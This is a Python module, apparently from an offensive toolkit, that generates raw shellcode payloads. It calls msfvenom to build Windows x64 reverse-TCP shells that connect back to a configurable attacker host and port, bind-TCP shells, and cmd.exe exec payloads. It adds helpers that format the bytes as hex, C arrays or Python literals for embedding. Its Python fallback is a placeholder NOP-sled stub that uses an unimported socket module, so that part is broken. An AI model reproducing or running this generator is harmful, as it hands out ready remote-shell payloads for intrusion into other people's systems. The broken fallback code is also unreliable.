"""
Shellcode Generator — Generate raw shellcode payloads
"""

import os
import struct
import subprocess
from typing import Dict, List, Optional, Any, Tuple
from dataclasses import dataclass, field

import sys
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from .stager import StagerConfig


@dataclass
class ShellcodeConfig(StagerConfig):
    """Shellcode configuration"""
    lhost: str = "127.0.0.1"
    lport: int = 4444
    platform: str = "windows"
    architecture: str = "x64"
    type: str = "reverse_tcp"  # reverse_tcp, bind_tcp, download_execute
    inject_method: str = "create_thread"


class ShellcodeGenerator:
    """
    Generate raw shellcode payloads
    
    Supports:
    - Reverse TCP
    - Bind TCP
    - Download and execute
    - Msfvenom integration
    - Custom shellcode
    """
    
    def __init__(self, config: Optional[ShellcodeConfig] = None):
        self.config = config or ShellcodeConfig()
        self._ensure_output_dir()
    
    def _ensure_output_dir(self):
        os.makedirs(self.config.output_dir, exist_ok=True)
    
    def generate(self, config: Optional[ShellcodeConfig] = None) -> Tuple[str, bytes]:
        """
        Generate shellcode
        
        Args:
            config: Override configuration
            
        Returns:
            (filename, content) tuple
        """
        if config:
            self.config = config
        
        # Try msfvenom first
        if self._check_msfvenom():
            return self._generate_msfvenom()
        
        # Fallback to Python-generated
        return self._generate_python()
    
    def _check_msfvenom(self) -> bool:
        """Check if msfvenom is available"""
        try:
            subprocess.run(["msfvenom", "--version"], capture_output=True, check=False)
            return True
        except:
            return False
    
    def _generate_msfvenom(self) -> Tuple[str, bytes]:
        """Generate shellcode using msfvenom"""
        lhost = self.config.lhost
        lport = self.config.lport
        platform = self.config.platform
        arch = self.config.architecture
        
        if self.config.type == "reverse_tcp":
            payload = f"{platform}/{arch}/shell_reverse_tcp"
            cmd = [
                "msfvenom",
                "-p", payload,
                f"LHOST={lhost}", f"LPORT={lport}",
                "-f", "raw",
                "-o", os.path.join(self.config.output_dir, "shellcode.bin")
            ]
        elif self.config.type == "bind_tcp":
            payload = f"{platform}/{arch}/shell_bind_tcp"
            cmd = [
                "msfvenom",
                "-p", payload,
                f"LPORT={lport}",
                "-f", "raw",
                "-o", os.path.join(self.config.output_dir, "shellcode.bin")
            ]
        else:
            payload = f"{platform}/{arch}/exec"
            cmd = [
                "msfvenom",
                "-p", payload,
                f"CMD=cmd.exe",
                "-f", "raw",
                "-o", os.path.join(self.config.output_dir, "shellcode.bin")
            ]
        
        try:
            subprocess.run(cmd, capture_output=True, check=False)
            filepath = os.path.join(self.config.output_dir, "shellcode.bin")
            if os.path.exists(filepath):
                with open(filepath, 'rb') as f:
                    content = f.read()
                return "shellcode.bin", content
        except:
            pass
        
        return self._generate_python()
    
    def _generate_python(self) -> Tuple[str, bytes]:
        """Generate shellcode using Python"""
        lhost = self.config.lhost
        lport = self.config.lport
        
        # Simple reverse shell shellcode stub
        # In production, use actual shellcode
        shellcode = bytearray()
        
        # This is a placeholder - real shellcode would be generated
        # For demonstration, we create a simple structure
        shellcode.extend(b"\x90" * 100)  # NOP sled
        
        # Add encoded connection info
        lhost_bytes = socket.inet_aton(lhost)
        lport_bytes = struct.pack(">H", lport)
        shellcode.extend(lhost_bytes)
        shellcode.extend(lport_bytes)
        
        # Add shellcode type
        shellcode.append(0x01)  # reverse_tcp
        
        # Pad
        shellcode.extend(b"\x90" * 100)
        
        filepath = os.path.join(self.config.output_dir, "shellcode.bin")
        with open(filepath, 'wb') as f:
            f.write(shellcode)
        
        return "shellcode.bin", bytes(shellcode)
    
    def to_hex(self, shellcode: bytes) -> str:
        """Convert shellcode to hex string"""
        return '\\x' + '\\x'.join(f'{b:02x}' for b in shellcode)
    
    def to_c_array(self, shellcode: bytes) -> str:
        """Convert shellcode to C array"""
        return ', '.join(f'0x{b:02x}' for b in shellcode)
    
    def to_py_bytes(self, shellcode: bytes) -> str:
        """Convert shellcode to Python bytes"""
        return 'b"' + ''.join(f'\\x{b:02x}' for b in shellcode) + '"'
